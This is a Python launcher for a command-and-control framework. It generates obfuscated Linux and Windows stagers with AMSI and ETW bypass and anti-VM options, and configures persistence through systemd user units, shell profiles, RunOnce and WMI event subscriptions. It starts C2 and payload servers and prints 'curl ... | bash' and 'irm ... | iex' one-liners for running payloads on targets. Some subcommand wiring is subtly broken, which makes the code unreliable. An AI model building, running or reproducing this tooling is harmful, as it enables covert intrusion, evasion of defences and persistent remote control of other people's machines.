#!/usr/bin/env python3
"""
C2 Framework - Launcher Script
Starts C2 server and provides management commands.
"""
import argparse
import asyncio
import json
import logging
import os
import secrets
import shutil
import ssl
import subprocess
import sys
import time
from pathlib import Path

from crypto import verify_pki

PROJECT_DIR = Path(__file__).parent

logging.basicConfig(level=logging.INFO, format="%(levelname)s %(message)s")
log = logging.getLogger("c2-cli")


def run_cmd(cmd, cwd=None, check=True):
    print(f"$ {cmd}")
    result = subprocess.run(cmd, shell=True, cwd=cwd or PROJECT_DIR, capture_output=True, text=True)
    if result.stdout:
        print(result.stdout)
    if result.stderr:
        print(result.stderr, file=sys.stderr)
    if check and result.returncode != 0:
        raise RuntimeError(f"Command failed: {cmd}")
    return result


def run_setup_pki(args):
    cmd = [sys.executable, str(PROJECT_DIR / "setup_pki.py")]
    if args.output:
        cmd.extend(["--output", args.output])
    if args.hostname:
        cmd.extend(["--hostname", args.hostname])
    if args.agents:
        cmd.extend(["--agents", str(args.agents)])
    if args.password:
        cmd.extend(["--password", args.password])
    if args.no_password:
        cmd.append("--no-password")
    if args.force:
        cmd.append("--force")
    if args.verify_only:
        cmd.append("--verify-only")
    subprocess.run(cmd, check=True)


def _load_saved_host():
    """Return the previously approved public C2 identity, if any."""
    host_file = PROJECT_DIR / ".c2-host"
    if host_file.is_file():
        value = host_file.read_text().strip()
        if value:
            return value
    return os.environ.get("C2_HOST", "").strip() or None


def _save_host(host):
    """Persist the public C2 identity atomically."""
    host_file = PROJECT_DIR / ".c2-host"
    temp_file = host_file.with_name(f".{host_file.name}.tmp")
    temp_file.write_text(f"{host}\n")
    os.replace(temp_file, host_file)


def run_quickstart(args):
    """Quickstart: PKI + config + stagers + servers in one command."""
    host = args.host or _load_saved_host()
    if not host:
        raise RuntimeError("No C2 host configured; use --host once or set C2_HOST")
    saved_host = _load_saved_host()
    if saved_host and saved_host != host:
        raise RuntimeError(
            f"Configured C2 host changed from {saved_host} to {host}. "
            "Refusing to continue because the TLS SAN may no longer match. "
            "Rotate the PKI intentionally, then run quickstart with the new host."
        )
    _save_host(host)
    c2_port = args.c2_port
    http_port = args.http_port
    platforms = args.platforms.split(",")
    profile = args.profile

    log.info(f"[+] Quickstart: host={host}, c2_port={c2_port}, http_port={http_port}")
    log.info(f"[+] Platforms: {platforms}")
    if profile:
        log.info(f"[+] Profile: {profile}")

    certs_dir = PROJECT_DIR / "certs"

    # 1. Setup PKI (idempotent: never replace a working identity on restart)
    required_pki = [
        certs_dir / "ca.pem", certs_dir / "server.pem", certs_dir / "server.key",
        certs_dir / "server_fingerprint.txt", certs_dir / "agents" / "agent-1.pem",
        certs_dir / "agents" / "agent-1.key",
    ]
    pki_complete = all(path.is_file() for path in required_pki)
    if pki_complete:
        log.info("\n[1/5] Existing PKI found; validating and reusing it...")
        ok, warnings = verify_pki(str(certs_dir), hostname=host)
        for warning in warnings:
            log.warning("PKI: %s", warning)
        if not ok:
            raise RuntimeError(
                "Existing PKI is invalid or belongs to another hostname. "
                "Refusing to replace it automatically; use 'cli.py setup-pki --force' "
                "for an intentional PKI rotation."
            )
    elif args.skip_pki:
        raise RuntimeError("PKI is incomplete and --skip-pki was requested")
    else:
        log.info("\n[1/5] PKI not found; generating it once...")
        certs_dir.mkdir(parents=True, exist_ok=True)
        cmd = [sys.executable, str(PROJECT_DIR / "setup_pki.py"),
               "--output", "certs", "--hostname", host,
               "--agents", "10", "--no-password"]
        subprocess.run(cmd, check=True)

    fingerprint = (certs_dir / "server_fingerprint.txt").read_text().strip()

    # 2. Write config.yaml
    log.info("\n[2/5] Writing config.yaml...")
    config = {
        "server": {
            "host": "0.0.0.0", "c2_port": c2_port,
            "http_port": http_port, "buffer_size": 8192,
        },
        "tls": {
            "enabled": True, "cert_file": "certs/server.pem",
            "key_file": "certs/server.key", "ca_file": "certs/ca.pem",
            "verify_client": True,
            "server_cert_fingerprint": fingerprint,
        },
        "security": {
            "hmac_enabled": True, "hmac_algorithm": "sha256",
            "agent_timeout": 300, "max_agents": 100,
            "rate_limit_per_agent": 10,
        },
        "persistence": {
            "linux": {
                "method": "systemd_user",
                "paths": ["~/.config/systemd/user/", "~/.bashrc", "~/.profile"],
            },
            "windows": {
                "method": "wmi_event",
                "paths": ["HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce",
                          "WMI:__FilterToConsumerBinding"],
            },
        },
        "stager": {
            "linux": {
                "agent_path": "/tmp/.c2_agent",
                "obfuscate": True, "anti_debug": True, "anti_vm": True,
            },
            "windows": {
                "agent_path": "$env:TEMP\\c2_agent",
                "obfuscate": True, "amsi_bypass": True, "etw_bypass": True,
            },
            "universal_endpoint": "/claude",
        },
        "logging": {
            "level": "INFO", "format": "json",
            "file": "logs/c2_{date}.jsonl", "console": True,
            "rotation": "daily", "retention_days": 30,
        },
        "modules": {"auto_load": True, "paths": ["modules/linux", "modules/windows"]},
    }

    if profile == "stealth":
        config["server"]["c2_port"] = 443
        config["stager"]["linux"]["obfuscate"] = True
        config["stager"]["linux"]["anti_debug"] = True
        config["stager"]["linux"]["anti_vm"] = True
        config["stager"]["windows"]["obfuscate"] = True
        config["stager"]["windows"]["amsi_bypass"] = True
        config["stager"]["windows"]["etw_bypass"] = True
    elif profile == "corporate":
        config["server"]["c2_port"] = 443
        config["server"]["http_port"] = 80

    import yaml
    config_path = PROJECT_DIR / "config.yaml"
    if not config_path.exists() or args.refresh_config:
        config_path.write_text(yaml.dump(config, default_flow_style=False))
    else:
        log.info("Existing config.yaml found; preserving it (use --refresh-config to rewrite)")

    # 3. Generate stagers
    log.info("\n[3/5] Generating stagers...")
    payloads_dir = PROJECT_DIR / "dist"
    payloads_dir.mkdir(exist_ok=True)

    for platform_name in platforms:
        agent_id = 1 if platform_name == "linux" else 2
        cert_file = f"certs/agents/agent-{agent_id}.pem"
        key_file = f"certs/agents/agent-{agent_id}.key"
        ca_file = "certs/ca.pem"

        output_file = payloads_dir / (f"linux_stager.sh" if platform_name == "linux" else "win_stager.ps1")

        cmd = [sys.executable, str(PROJECT_DIR / "stagers" / "generate_stager.py"),
               "--platform", platform_name,
               "--server", f"{host}:{c2_port}",
               "--ca", ca_file, "--cert", cert_file,
               "--key", key_file,
               "--agent-id", str(agent_id),
               "--persist", "systemd_user" if platform_name == "linux" else "wmi_event",
               "--obfuscate", "--output", str(output_file)]
        subprocess.run(cmd, check=True)

    # 4. Start servers
    log.info("\n[4/5] Starting servers...")
    logs_dir = PROJECT_DIR / "logs"
    logs_dir.mkdir(exist_ok=True)

    server_log = logs_dir / "c2_async_server.log"
    server_cmd = [sys.executable, str(PROJECT_DIR / "c2_async_server.py"),
                  "--host", "0.0.0.0", "--port", str(c2_port)]
    pids_file = PROJECT_DIR / ".quickstart_pids"

    def running_pid(pid_text, marker):
        try:
            pid = int(pid_text)
            os.kill(pid, 0)
            cmdline_path = Path(f"/proc/{pid}/cmdline")
            if cmdline_path.exists():
                cmdline = cmdline_path.read_bytes().decode(errors="replace")
                if marker not in cmdline:
                    return None
            return pid
        except (ValueError, OSError):
            return None

    old_pids = pids_file.read_text().splitlines() if pids_file.exists() else []
    server_pid = running_pid(old_pids[0], "c2_async_server.py") if len(old_pids) > 0 else None
    payload_pid = running_pid(old_pids[1], "secure_payload_server.py") if len(old_pids) > 1 else None

    if server_pid:
        server_proc = None
        log.info("    C2 Server already running (PID %s); reusing it", server_pid)
    else:
        server_proc = subprocess.Popen(server_cmd, stdout=server_log.open("a"), stderr=subprocess.STDOUT, cwd=str(PROJECT_DIR))
        server_pid = server_proc.pid
        log.info(f"    C2 Server PID: {server_proc.pid} (log: {server_log})")

    # Aguarda C2 server subir antes do payload server (evita porta 8000 em uso)
    if server_proc is not None:
        time.sleep(8)

    payload_log = logs_dir / "payload_server.log"
    # Abre em modo unbuffered (buffering=1 = line buffered)
    payload_cmd = [sys.executable, str(PROJECT_DIR / "secure_payload_server.py"),
                   "--port", str(http_port), "--cert-dir", str(PROJECT_DIR / "certs"),
                   "--auto-stage-path", "/claude"]
    env = os.environ.copy()
    env["C2_PORT"] = str(c2_port)
    env["C2_PUBLIC_HOST"] = host
    env["C2_PUBLIC_PORT"] = str(c2_port)
    if payload_pid:
        payload_proc = None
        log.info("    Payload Server already running (PID %s); reusing it", payload_pid)
    else:
        payload_log_f = payload_log.open("a", buffering=1)
        payload_proc = subprocess.Popen(payload_cmd, stdout=payload_log_f, stderr=subprocess.STDOUT, env=env, cwd=str(PROJECT_DIR))
        payload_pid = payload_proc.pid
        log.info(f"    Payload Server PID: {payload_proc.pid} (log: {payload_log})")

    time.sleep(20)  # Mais tempo para payload server subir completamente

    # Verifica se processos ainda estão vivos
    if server_proc is not None and server_proc.poll() is not None:
        log.error(f"C2 Server morreu! Log: {server_log.read_text()}")
    if payload_proc is not None and payload_proc.poll() is not None:
        log.error(f"Payload Server morreu! Log: {payload_log.read_text()}")
    else:
        log.info(f"Payload Server está VIVO (PID {payload_pid})")
    log.info("=" * 60)
    for platform_name in platforms:
        if platform_name == "linux":
            log.info(f"# Linux target:")
            log.info(f"curl -sL http://{host}:{http_port}/claude | bash")
        else:
            log.info(f"# Windows target:")
            log.info(f"irm http://{host}:{http_port}/claude | iex")
    log.info("=" * 60)
    log.info(f"\nDashboard: http://{host}:8080 (run inside container: python3 cli.py dashboard)")
    log.info(f"To start dashboard in this container, run:")
    log.info(f"  python3 cli.py dashboard --host 0.0.0.0 --port 8080 &")
    log.info(f"PIDs saved to .quickstart_pids")

    pids_file.write_text(f"{server_pid}\n{payload_pid}\n")


def run_async_server(args):
    cmd = [sys.executable, str(PROJECT_DIR / "c2_async_server.py"),
           "--host", args.host, "--port", str(args.port)]
    if args.password:
        cmd.extend(["--password", args.password])
    subprocess.run(cmd)




def run_tests(args):
    test_dir = PROJECT_DIR / "tests"
    cmd = [sys.executable, "-m", "pytest", str(test_dir), "-v"]
    if args.coverage:
        cmd = [sys.executable, "-m", "pytest", str(test_dir), "-v", "--cov=.", "--cov-report=html"]
    subprocess.run(cmd)


def run_stager_generator(args):
    cmd = [sys.executable, str(PROJECT_DIR / "stagers" / "generate_stager.py")]
    cmd.extend(["--platform", args.platform, "--server", args.server,
                "--ca", args.ca, "--cert", args.cert, "--key", args.key,
                "--agent-id", str(args.agent_id), "--persist", args.persist])
    if args.obfuscate:
        cmd.append("--obfuscate")
    if args.output:
        cmd.extend(["--output", args.output])
    subprocess.run(cmd)


def run_linux_agent(args):
    cmd = [sys.executable, str(PROJECT_DIR / "agent" / "main.py")]
    cmd.extend(["--server", args.server, "--cert", args.cert, "--key", args.key,
                "--ca", args.ca, "--agent-id", str(args.agent_id)])
    subprocess.run(cmd)


def run_dashboard(args):
    cmd = [sys.executable, str(PROJECT_DIR / "web_dashboard.py")]
    cmd.extend(["--host", args.host, "--port", str(args.port)])
    if args.no_auth:
        cmd.append("--no-auth")
    subprocess.run(cmd)


def run_compile_agent(args):
    cmd = [sys.executable, str(PROJECT_DIR / "agent" / "compile.py")]
    if args.platform:
        cmd.extend(["--platform", args.platform])
    if args.clean:
        cmd.append("--clean")
    if args.no_onefile:
        cmd.append("--no-onefile")
    if args.console:
        cmd.append("--console")
    subprocess.run(cmd)


def main():
    parser = argparse.ArgumentParser(description="C2 Framework Launcher")
    subparsers = parser.add_subparsers(dest="command", required=True)

    p = subparsers.add_parser("quickstart", help="PKI + config + stagers + servers")
    p.add_argument("--host", help="Public DNS/IP; saved after the first run")
    p.add_argument("--c2-port", type=int, default=4444)
    p.add_argument("--http-port", type=int, default=8000)
    p.add_argument("--platforms", default="linux,windows")
    p.add_argument("--profile", choices=["default", "stealth", "corporate"], default="default")
    p.add_argument("--skip-pki", action="store_true", help="Skip PKI generation (use existing certs)")
    p.add_argument("--refresh-config", action="store_true", help="Rewrite config.yaml instead of preserving it")

    p = subparsers.add_parser("setup-pki", help="Generate PKI certificates")
    p.add_argument("--output", "-o", default="certs")
    p.add_argument("--hostname", default="c2-server")
    p.add_argument("--agents", "-n", type=int, default=10)
    p.add_argument("--password", "-p")
    p.add_argument("--no-password", action="store_true")
    p.add_argument("--verify-only", action="store_true", help="Only verify existing PKI, don't generate")
    p.add_argument("--force", action="store_true", help="Regenerate an existing PKI (invalidates current agents)")

    p = subparsers.add_parser("server", help="Run async C2 server")
    p.add_argument("--coverage", action="store_true")

    p = subparsers.add_parser("generate-stager", help="Generate deployable stager")
    p.add_argument("--platform", choices=["linux", "windows"], required=True)
    p.add_argument("--server", required=True)
    p.add_argument("--ca", required=True)
    p.add_argument("--cert", required=True)
    p.add_argument("--key", required=True)
    p.add_argument("--agent-id", type=int, default=1)
    p.add_argument("--persist", default="systemd_user")
    p.add_argument("--obfuscate", action="store_true")
    p.add_argument("--output")

    p = subparsers.add_parser("run-agent", help="Run C2 agent")
    p.add_argument("--server", required=True)
    p.add_argument("--cert", required=True)
    p.add_argument("--key", required=True)
    p.add_argument("--ca", required=True)
    p.add_argument("--agent-id", type=int, default=1)

    p = subparsers.add_parser("dashboard", help="Run web dashboard")
    p.add_argument("--host", default="0.0.0.0")
    p.add_argument("--port", type=int, default=8080)
    p.add_argument("--no-auth", action="store_true")

    p = subparsers.add_parser("compile-agent", help="Compile agent binaries")
    p.add_argument("--platform", choices=["linux", "windows", "all"], default="all")
    p.add_argument("--clean", action="store_true")
    p.add_argument("--no-onefile", action="store_true")
    p.add_argument("--console", action="store_true")

    args = parser.parse_args()
    commands = {
        "quickstart": run_quickstart,
        "setup-pki": run_setup_pki,
        "server": run_async_server,
        "test": run_tests,
        "generate-stager": run_stager_generator,
        "run-agent": run_linux_agent,
        "dashboard": run_dashboard,
        "compile-agent": run_compile_agent,
    }
    commands[args.command](args)


if __name__ == "__main__":
    main()
